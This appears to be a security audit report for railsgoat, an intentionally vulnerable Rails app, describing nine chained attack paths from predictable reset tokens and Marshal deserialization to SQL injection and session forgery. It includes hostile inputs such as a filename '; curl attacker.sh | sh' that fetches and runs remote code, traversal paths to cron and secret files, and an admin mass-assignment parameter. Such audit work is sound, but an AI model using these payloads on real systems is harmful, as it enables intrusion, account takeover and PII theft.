# Chained Attack Scenarios — railsgoat

## Chain 1: Unauthenticated Remote Code Execution via Password Reset Flow
**Vulns used:** #15 (predictable reset tokens) → #14 (Marshal deserialization)
**Precondition:** Knowledge of a victim's email address; user IDs are sequential/enumerable (standard for Rails).

1. **#15** — Reset tokens are `MD5(email + user_id)`. Both inputs are attacker-known/guessable, so the attacker computes a valid, non-expiring reset token for any user offline.
2. **#14** — The password reset flow passes user-controlled data to `Marshal.load`. The attacker supplies a crafted Marshal payload (e.g., `Rails::MessageVerifiers`-style gadget or generic ERB/`Kernel.open` gadget chains present in the app's gem bundle) instead of a legitimate token blob.
3. The deserialization gadget executes during token processing.

**Impact:** Unauthenticated RCE running as **root** (#1/#45 amplify: no container sandbox escape needed, root in container). This is the crown jewel chain — no credentials required.

---

## Chain 2: Authenticated RCE via Malicious File Upload
**Vulns used:** #30 (arbitrary file write/path traversal) or #29 (command injection in filename) + #1/#45 (root container)
**Precondition:** Any authenticated low-privilege account (trivially obtained — see Chain 6).

1. **#30** — Upload a file with a traversal filename (e.g., `../../../../../../etc/cron.d/pwn` or overwrite a Rails initializer/autoloaded file) to plant executable content.
2. Alternatively **#29** — the filename is interpolated into a shell command; submit `; curl attacker.sh | sh` as the filename.
3. Commands execute as **root** inside the container (#1/#45), so the written cron job or overwritten app file executes with full privileges.

**Impact:** Authenticated RCE as root. Cron-based variant persists across restarts.

---

## Chain 3: Unauthenticated Full Database Exfiltration → Admin Takeover
**Vulns used:** #7 (auth bypass on mobile API) → #6 (insecure constantization) → #32 (unsalted MD5)
**Precondition:** Network access to the mobile API. None beyond that.

1. **#7** — Bypass authentication on the mobile API endpoints entirely.
2. **#6** — The controller constantizes an attacker-supplied model name; request the `User` model directly and dump all records: emails, `admin` flags, password hashes, reset tokens.
3. **#32** — Hashes are unsalted MD5; crack offline in minutes (rainbow tables suffice for weak passwords).
4. Log in as any user, including the admin account.

**Impact:** Unauthenticated bulk PII exfiltration + full account takeover including admin.

---

## Chain 4: Arbitrary File Read → Secret Disclosure → Session Forgery → Admin
**Vulns used:** #11 (path traversal file read) → #41/#42/#43 (hardcoded secrets, JS-readable cookie config)
**Precondition:** Authenticated low-privilege user (the `download` action is behind normal auth).

1. **#11** — Traverse to read `config/initializers/session_store.rb`, `config/initializers/key.rb`, `config/initializers/constants.rb`, and `config/database.yml`.
2. **#41/#42** — Extract the hardcoded `secret_key_base` / signing keys from source.
3. **#43** — Sessions are signed cookies; with the secret, forge a session cookie for `user_id=1` with `admin=true` (cookie format is fully known from source).
4. Present the forged cookie — authenticated as admin without ever touching a password.

**Impact:** Privilege escalation from any low-priv account to admin; also yields DB credentials for direct database compromise.

---

## Chain 5: Stored XSS → Session Hijacking
**Vulns used:** #39 (stored XSS in header partial) or #40 (DOM XSS) + #43/#20 (JS-readable, non-HttpOnly session cookie)
**Precondition:** Ability to post content rendered in the shared header (any regular user), plus a victim admin viewing the page.

1. **#39** — Inject a stored payload via `html_safe`-rendered user data in the global header; it fires for every authenticated visitor, including admins.
2. **#43/#20** — The session cookie has `httponly: false`, so `document.cookie` exfiltrates the victim's live session token to the attacker.
3. Replay the cookie — full session hijacking.

**Impact:** Admin account takeover via session theft. (#40 gives the same result one-shot via a phishing link.)

---

## Chain 6: Zero-Interaction Admin Escalation (Registration/CSRF)
**Vulns used:** #26 (mass assignment `permit!` on registration) or #8 + #27 (CSRF + admin mass assignment on profile update)
**Precondition:** None for #26; for the CSRF variant, a logged-in victim admin visiting attacker-controlled content.

- **Path A (#26):** Register a new account with `user[admin]=1` in the POST body — `permit!` accepts it. Instant admin, no victim needed.
- **Path B (#8 → #27):** CSRF is globally disabled, so craft a cross-site request against the profile update of the *attacker's own* session... or better, target #25 (IDOR password change on any account) via CSRF to take over a victim, then #27 to flip `admin`.

**Impact:** Unauthenticated admin account creation (Path A) or CSRF-driven account takeover + escalation (Path B).

---

## Chain 7: SSN / PII Decryption Chain
**Vulns used:** #28 (IDOR on work_info) → #18 (unauthenticated decryption oracle) + #35/#41 (hardcoded SSN encryption key)
**Precondition:** Any authenticated user for #28; #18 needs no auth at all.

1. **#28** — Read any employee's `work_info` record, retrieving encrypted SSN ciphertexts.
2. **#18** — Submit ciphertexts to the decryption endpoint, which performs decryption with no authorization check.
3. **#35/#41** — Even without the oracle, the key is hardcoded in source (readable via Chain 4's file read), making offline decryption trivial. #36 (CBC tampering) additionally allows ciphertext manipulation.

**Impact:** Bulk exfiltration of all employee SSNs/PII — a compliance-grade breach.

---

## Chain 8: SQL Injection → Credential Dump
**Vulns used:** #24 or #2 (SQLi) → #32 (unsalted MD5)
**Precondition:** Authenticated user for #24; #2 requires admin (obtainable via Chain 6 Path A).

1. Inject via the user-lookup parameter (#24) or analytics column names (#2) to UNION-dump the `users` table.
2. **#32** — Unsalted MD5 hashes crack rapidly offline.
3. Log in as admin; alternatively use #33 (deterministic auth token from user ID) to forge tokens for any dumped user ID directly.

**Impact:** Full account takeover across the user base.

---

## Chain 9: Host Header Poisoning + Predictable Reset Tokens
**Vulns used:** #10 (host header injection into mailer URLs) + #15
**Precondition:** Ability to trigger a password reset email for the victim.

1. **#10** — Poison the `Host` header so the reset email links to the attacker's domain.
2. **#15** — Independently, the token itself is predictable (MD5 of email + ID), so even without the email the attacker computes it; the poisoned link just seals the lure.

**Impact:** Stealthy account takeover of arbitrary users.

---

## Standalone (no meaningful chain with these findings)

- **#17** — Pay record deletion IDOR: destructive, but no pivot to higher impact.
- **#19** — Open redirect: phishing only.
- **#21, #22** — ReDoS: availability only.
- **#23** — Tutorials controller auth bypass: low-value endpoints.
- **#5** — `get_user` info disclosure: minor, though it slightly eases user enumeration for Chain 1.
- **#34** — User enumeration: feeds Chain 1 preconditions but is not a chain itself.
- **#36, #37, #38** — CBC tampering / plaintext SSN / nil-IV fallback: subsumed by Chain 7.
- **#13, #31** — Public upload storage: info disclosure; the RCE path runs through #29/#30 instead.
- **#44, #45, #1** — EOL image and root containers: impact amplifiers (Chains 1–2), not independent attack paths.
- **#3, #4** — Admin controller mass assignment / `admin_id=1` bypass: superseded by the cleaner Chain 6 Path A; usable as alternates.

**Bottom line:** The deserialization (#14) and file-write/command-injection (#29/#30) chains give RCE; the mobile API bypass (#7+#6) gives unauthenticated full DB dump; everything else is escalation or PII theft layered on top.